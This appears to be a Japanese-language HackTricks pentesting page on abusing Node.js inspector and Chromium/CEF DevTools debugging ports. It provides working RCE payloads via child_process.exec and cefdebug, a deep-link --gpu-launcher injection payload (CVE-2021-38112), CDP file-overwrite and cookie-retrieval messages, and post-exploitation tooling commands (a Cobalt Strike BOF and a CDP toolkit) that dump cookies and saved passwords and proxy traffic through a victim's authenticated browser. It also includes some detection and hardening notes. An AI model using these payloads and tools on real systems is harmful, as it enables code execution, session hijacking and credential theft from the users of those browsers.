# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Nodeインスペクター／CEFデバッグの悪用

{{#include ../../banners/hacktricks-training.md}}

過去の実践例としては、MultimasterのウォークスルーやCVE-2019-1414のVisual Studio Codeデバッガー攻撃があります。すべての現行ElectronまたはChromiumの対象で同じプリミティブが使えると決めつけず、バージョン固有の参考情報として活用してください。<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>基本情報

[ドキュメントより](https://nodejs.org/learn/getting-started/debugging)：`--inspect`スイッチを指定して起動すると、Node.jsプロセスはデバッグクライアントからの接続を待ち受けます。**デフォルト**では、ホストとポート **`127.0.0.1:9229`** で待ち受けます。各プロセスには**一意の** **UUID**も割り当てられます。<sup>[[4]](#references)</sup>

接続するには、インスペクタークライアントがホストアドレス、ポート、UUIDを把握し、指定する必要があります。完全なURLは、たとえば`ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e`のようになります。<sup>[[4]](#references)</sup>

> [!WARNING]
> デバッガーは**Node.jsの実行環境に完全にアクセスできる**ため、このポートへの接続が可能な悪意ある攻撃者は、Node.jsプロセスの権限で任意のコードを実行できる可能性があります（**権限昇格のおそれ**）。<sup>[[4]](#references)</sup>

インスペクターを起動する方法はいくつかあります。<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

インスペクターを有効にしたプロセスを起動すると、次のような表示が現れます。<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

**CEF**（**Chromium Embedded Framework**）ベースのプロセスでは、`--remote-debugging-port=9222`を指定してデバッガーを公開できます。これにより、Node.jsインスペクターではなく[**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/)経由でブラウザーが公開されるため、Node.jsの`process`ベースのペイロードは、デフォルトでは直接適用できません。<sup>[[2]](#references)[[5]](#references)</sup>

デバッグ対象のブラウザーを起動すると、次のような表示が現れます。<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>CDPエンドポイントの列挙と操作

HTTPの探索用エンドポイントでは、**ブラウザー**のWebSocketと、個々の**ターゲット**（タブ、ワーカー、拡張機能など）のWebSocketが区別されます。ブラウザーのエンドポイントには`/json/version`を、ターゲットには`/json/list`を問い合わせます。返された`webSocketDebuggerUrl`の値を使って、CDPのJSON-RPC風メッセージを直接送信できます。<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

たとえば、`websocat "$BROWSER_WS"`で接続し、`{"id":1,"method":"Target.getTargets"}`または`{"id":2,"method":"Storage.getCookies"}`を送信します。ページターゲット（`websocat "$PAGE_WS"`）では、`Runtime.evaluate`はそのレンダラー内で実行され、`Page.captureScreenshot`はBase64エンコードされたスクリーンショットを返します。`document.cookie`では`HttpOnly` Cookieを確認できませんが、一方、`Storage.getCookies`はブラウザーにCookieストアの情報を要求します。<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### ブラウザー、WebSocket、同一オリジンポリシー <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

Webブラウザーで開いたWebサイトは、ブラウザーのセキュリティモデルに従ってWebSocketおよびHTTPリクエストを送信できます。**一意のデバッグセッションIDを取得する**には、**最初のHTTP接続**が必要です。**同一オリジンポリシー**により、Webサイトが**このHTTP接続**を行うことは**防がれます**。追加のセキュリティ対策として[**DNSリバインディング攻撃**](https://en.wikipedia.org/wiki/DNS_rebinding)**、** Node.jsは接続の **「Host」ヘッダー**が**IPアドレス**を指定しているか、または 厳密に **`localhost`** が指定されているかを検証します。<sup>[[4]](#references)</sup>

> [!TIP]
> この**セキュリティ対策により、インスペクターを悪用して**、**HTTPリクエストを送信するだけで**コードを実行することを防ぎます（SSRFの脆弱性を悪用すれば可能です）。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>実行中のプロセスでインスペクターを起動する

実行中のNode.jsプロセスに**SIGUSR1シグナル**を送信すると、デフォルトのポートで**インスペクターを起動**できます。ただし、十分な権限が必要です。そのため、**プロセス内の情報への特権アクセス**が可能になる場合はありますが、直接的な権限昇格にはなりません。<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> コンテナでは、プロセスを**停止して新たに起動する**方法で`--inspect`を指定することは**できません**。プロセスとともに**コンテナ**が **強制終了される**ためです。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>インスペクター／デバッガーへの接続

**Chromiumベースのブラウザー**に接続するには、ChromeまたはEdgeでそれぞれ`chrome://inspect`または`edge://inspect`のURLにアクセスします。Configureボタンをクリックし、**対象のホストとポート**が正しく表示されていることを確認します。画像はリモートコード実行（RCE）の例を示しています。<sup>[[2]](#references)[[4]](#references)</sup>

![デバッガーにアクセスするためのURLが表示されます。例：ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d - インスペクター／デバッガーへの接続：Chromiumベースのブラウザーに接続するには、...](<../../images/image (674).png>)

**コマンドライン**から、次のようにデバッガー／インスペクターに接続できます。<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

このツール[**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug)を使うと、ローカルで実行中のインスペクターを**検出し**、そこに**コードを挿入**できます。<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> ブラウザーに[**Chrome DevTools Protocol**](https://chromedevtools.github.io/devtools-protocol/)経由で接続している場合、**Node.jsのRCEエクスプロイトは機能しない**ことに注意してください（興味深い使い方を見つけるには、APIを確認する必要があります それを使ってできること）。<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>Node.jsデバッガー／インスペクターでのRCE

> [!TIP]
> ElectronのXSSから[**RCEを実行する方法**](../../desktop-application-security/electron-desktop-apps/index.html)を探している場合は、このページを確認してください。

Nodeの**インスペクター**に**接続**できる場合に**RCE**を実現する一般的な方法として、次のようなものがあります（**Chrome DevTools Protocolへの接続では機能しない**ようです）。<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Chrome DevTools Protocolのペイロード

APIはこちらで確認できます：[https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/)。<sup>[[5]](#references)</sup>
このセクションでは、このプロトコルの悪用に使われた興味深い手法を紹介します。

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Chrome 136以降のデフォルトプロファイル制限

**Chrome 136**以降では、`--remote-debugging-port`と`--remote-debugging-pipe`を**Chromeのデフォルトデータディレクトリ**に対して指定しても、Chromeは無視します。これらのオプションを使うには、標準以外の`--user-data-dir`を指定する必要があります。別個の暗号化キーと分離されたブラウザー状態により、単純なフラグ指定の手法でユーザーの通常の認証済みプロファイルが露出するのを防ぎます。このChrome固有の制限が、古いChromeビルド、Chrome for Testing、Electron／CEFアプリケーション、その他のChromium派生ブラウザーにも当てはまると、確認なしに想定しないでください。<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

したがって、`--remote-debugging-port`のみを指定して起動されたChromeプロセスが現在存在することだけでは、CDPが**有効になった**証拠にはなりません。リスナーと`/json/version`を確認し、実際にどのプロファイルがそのプロセスを支えているかを特定してください。<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>ディープリンク経由のパラメーターインジェクション

[**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)では、Rhino Securityは、CEFベースのアプリケーションがシステムにカスタムUR**I**（workspaces://index.html）を登録していたことを発見しました。このURIは完全なURIを受け取り、その後、URIから一部を構成した設定を使ってCEFベースのアプリケーションを**起動し**ました。<sup>[[8]](#references)</sup>

URIパラメーターがURLデコードされ、CEF基本アプリケーションの起動に使用されていたことが判明しました。その結果、ユーザーは**コマンドライン**にフラグ **`--gpu-launcher`** を**注入**し、任意のものを実行できました。<sup>[[8]](#references)</sup>

そのため、次のようなペイロードを使うと：

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

calc.exeが実行されます。<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>ファイルの上書き

**ダウンロードしたファイルの保存先フォルダーを変更**し、ファイルをダウンロードして、アプリケーションで頻繁に使われる**ソースコード**を**上書き**することで、**悪意のあるコード**を仕込めます。<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>WebDriverによるRCEと情報流出

STAR Labsは、外部に公開されたWebDriver/CDPサービスにより、任意のファイル読み取りやRCEが可能になることを示しました。一部の構成では、DNSリバインディングによって攻撃チェーンが完成する場合があります。<sup>[[9]](#references)</sup>

ChromeDriverのWebDriverサービスは、Chrome DevTools/CDPとは別のものです。その[`goog:chromeOptions.binary`ケイパビリティ](https://developer.chrome.com/docs/chromedriver/capabilities)は、新しいセッション用に起動するブラウザー実行ファイルを指定します。権限のない呼び出し元がrootとして実行中のChromeDriverサービスにアクセスでき、呼び出し元が制御する実行ファイルパスを指定してセッションを送信できる場合、その起動によってサービスの権限境界を越えられる可能性があります。`/sessions`の応答が空でも、新しいセッションを作成できるかどうかは判断できません。この経路が利用可能だと結論づける前に、プロセスの所有者、実際のリスナーへの到達可能性、セッションの認可、実行ファイルへのアクセス、そして隔離状態を確認してください。プロセス名や一般的なポートだけでは不十分です。[Googleのセキュリティガイダンス](https://developer.chrome.com/docs/chromedriver/security-considerations)では、ChromeDriverを権限のないアカウントで実行するよう推奨しています。受動的な列挙では、WebDriverセッションを作成すべきではありません。

ブラウザー自動化とChromiumのセキュリティに関する過去の事例については、Counter WebDriverの解説とProject Zeroの問題773、1742、1944も参照してください。<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>実行中のChromiumプロセス内でCDPを有効にする

Chromeのデフォルトプロファイルに関する制限がブロックするのは、コマンドラインによる有効化経路だけです。ブラウザープロセスを操作できるだけの、同一ユーザーとしてのアクセス権があれば、オリジナルの[**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler)と、Cobalt Strikeの[**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF)は、Chromiumの非エクスポート関数である `content::DevToolsAgentHost::StartRemoteDebuggingServer`を、すでに実行中の`chrome.exe`または`msedge.exe`内で呼び出します。したがってエンドポイントは実際のプロファイルに属し、そのタブ、拡張機能、Cookie、認証済み状態が維持されます。<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

通常のx64版Chrome/Edgeプロセスでは、BOFはブラウザーウィンドウと読み込まれている`chrome.dll`/`msedge.dll`を見つけ、リモートPEからマスク付きシグネチャをスキャンし、スタブとコンテキストブロックを割り当て、ウィンドウプロシージャを一時的に置き換え、ブラウザーの**UIスレッド**で最終呼び出しをディスパッチします。関連するランタイム入力は`StartRemoteDebuggingServer`、Chromiumの`operator new`、`TCPServerSocketFactory::CreateForHttpServer`、およびファクトリーのvtableです。必須シグネチャのいずれかで一意の一致が見つからない場合、実行は停止します。<sup>[[15]](#references)[[16]](#references)</sup>

BOFはブラウザーモードと任意のポートを受け取ります。その後、ヘルパースクリプトでエンドポイントを検証し、Cookieを収集できます。`chrome-iso`は、ChromeのWindowsプロセス分離境界を対象とする別の経路です。<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

`chrome-iso`経路では、分離されたプロセスへのクエリ限定ハンドルのみを使用します。稼働中のプロセスとPEイメージサイズが一致する、インストール済みの`chrome.dll`を特定し、そのローカルイメージからシンボルを解決し、Chromiumの`WindowImpl`ディスパッチと同期`WM_COPYDATA`、および既存イメージのUser32フックを使ってUIスレッドに到達します。<sup>[[16]](#references)</sup>

> [!WARNING]
> これは**侵害後のブラウザープロセス操作**手法であり、未認証のネットワークバイパスではありません。関連するC++シンボルはエクスポートされておらず、ブラウザーの更新後に変わる可能性があるため、ビルドに依存します。<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>ブラウザー更新後のシグネチャの更新

ターゲットにインストールされている`chrome.dll`または`msedge.dll`と完全に同じバージョン、およびそれに対応するPDBを使用してください。Windows SDKの`symchk.exe`でシンボルをダウンロードできます。その後、リポジトリのスクリプトで`StartRemoteDebuggingServer`を特定し、アロケーター／ソケットファクトリーの入力を導出するか、BOFに埋め込まれたすべてのシグネチャを検証します。<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

ヒットがゼロ、または複数ある場合、任意のアドレスで代用してはいけません。既知の`operator new`または`CreateForHttpServer`のパターンが大きく変わり、新しいマスクの基準にできない場合は、PDBと`pe_signature_finder.py`を使ってそのシンボルを調査し、ターゲットモジュール内で一意となるバイト列を導出してください。<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>CDP Toolkitによる認証済みブラウザーからのデータ取得

この手法は、App-Bound Encryption（ABE）をオフラインで復号したり、デバイスバインディングを解除したりするものではありません。その代わり、正規のブラウザーを**復号オラクル兼認証済み操作プロキシ**として扱います。`Storage.getCookies`は稼働中のブラウザーにCookieストアを照会し、ナビゲーション／スクリーンキャストのワークフローでは、リクエスト、ストレージ、エンタープライズ認証、デバイスバインド動作が被害者の既存ブラウザー内に保たれます。<sup>[[17]](#references)[[18]](#references)</sup>

ループバックのCDPリスナーをオペレーターのピボット経由でルーティングすると、[**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit)で一般的なアーティファクトを列挙して収集できます。<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

`discover`、`tabs list`、`cookies dump`、`tabs screenshot`は、主に`/json/version`、ターゲット一覧、`Storage.getCookies`、`Page.captureScreenshot`をラップしたものです。一方、履歴、ブックマーク、拡張機能、パスワードのメタデータを取得するには、一時的な`chrome://`/`edge://` WebUIターゲットが必要です。ツールキットは画面が描画されるのを待ってから、そのモデルまたはDOMを調べて結果を収集し、ターゲットを閉じます。<sup>[[17]](#references)[[18]](#references)</sup>

`saved-passwords dump`はさらに踏み込み、実際の保存済みログイン元を開き、認証情報フィールドにフォーカスを当て、CDP入力イベントでネイティブの自動入力候補を選択し、入力された値を読み取ります。オリジン／ポート／パスは、保存されたパスワードのレルムと厳密に一致する必要があります。候補のポップアップはブラウザーのネイティブ UI であるため、可視モードが確実な既定値です。<sup>[[17]](#references)[[18]](#references)</sup>

リアルタイムの操作には、`browser-takeover screencast`がフレームをストリーミングし、実際のターゲット（バックグラウンドモードや画面外モードを含む）に入力を送信します。一方、`browser-takeover proxy`はHTTPとHTTPSの`CONNECT`をローカルで受け付け、非表示のChromeターゲット経由で上流へのリクエストを行います。非表示のターゲットを利用できない場合は、バックグラウンドタブにフォールバックします。これにより被害者のネットワーク／認証コンテキストが維持されますが、返されたコンテンツを操作側のブラウザーがレンダリングするため、複雑なクライアントサイドアプリケーションでは忠実度が低くなります。<sup>[[17]](#references)[[18]](#references)</sup>

検出では、`--remote-debugging-*`のコマンドラインテレメトリだけに依存せず、ブラウザープロセスに対する不審なハンドルやメモリー操作（`PROCESS_VM_OPERATION`、`PROCESS_VM_WRITE`、スレッド作成）も相関分析してください。DLLインジェクションや、Chrome／Edgeが所有する予期しないループバック待ち受けソケットも確認してください。<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>侵害後

実環境で、Chromiumベースのブラウザーを使用しているユーザーのPCを**侵害した後**に、デバッグを有効にしてブラウザーを再起動し、ループバックポートを転送する歴史的な手法がありました。この方法では、選択したプロファイルを引き続き受け入れる製品／ビルドにおいて、被害者の閲覧状態が露出する可能性があります。ただし、Chrome 136以降では、既定のデータディレクトリに対してこの方法は機能しません。<sup>[[7]](#references)[[14]](#references)</sup>

元の再起動コマンドは、古いバージョンや特定バージョンを対象とする場合に備えて以下に残しています。2つ目のコマンドは現行Chromeでサポートされている形式ですが、被害者が通常使用する認証済み状態を再び開くのではなく、独立したプロファイルを作成します。<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

macOS固有のChromium再起動、拡張機能、CDPの手法については、[macOS Chromium Injection](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md)を参照してください。



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [HackTheBox - マルチマスター (IppSec)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug - CEF／Chromiumのデバッガー検査・悪用ツール](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414：Chrome DevTools Debuggerを介したVisual Studio Codeのリモートコード実行](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Node.jsデバッグガイド - はじめに](https://nodejs.org/learn/getting-started/debugging)
- [5] [Chrome DevTools プロトコル](https://chromedevtools.github.io/devtools-protocol/)
- [6] [corCTF 2021 解説 - saasme（Larry Yuan）](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [侵害後：Chromeのデバッグ機能を悪用して閲覧セッションをリモートから監視・制御する](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112：AWS WorkSpacesのリモートコード実行](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [こっちを見てるのか？ - DNSリバインディングとCDPを介したWebDriverのRCE（STAR Labs）](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [Counter Webdriver - ボットからRCEへ](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Google Project Zero Issue 773（Chromiumバグトラッカー）](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Google Project Zero Issue 1742（Chromiumバグトラッカー）](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Google Project Zero Issue 1944（Chromiumバグトラッカー）](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [セキュリティを強化するリモートデバッグスイッチの変更 - Chrome for Developers](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [実行中のEdgeブラウザーへのCDPの挿入：ランタイムブラウザー計測の詳細](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps - クッキーモンスターの帰還](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
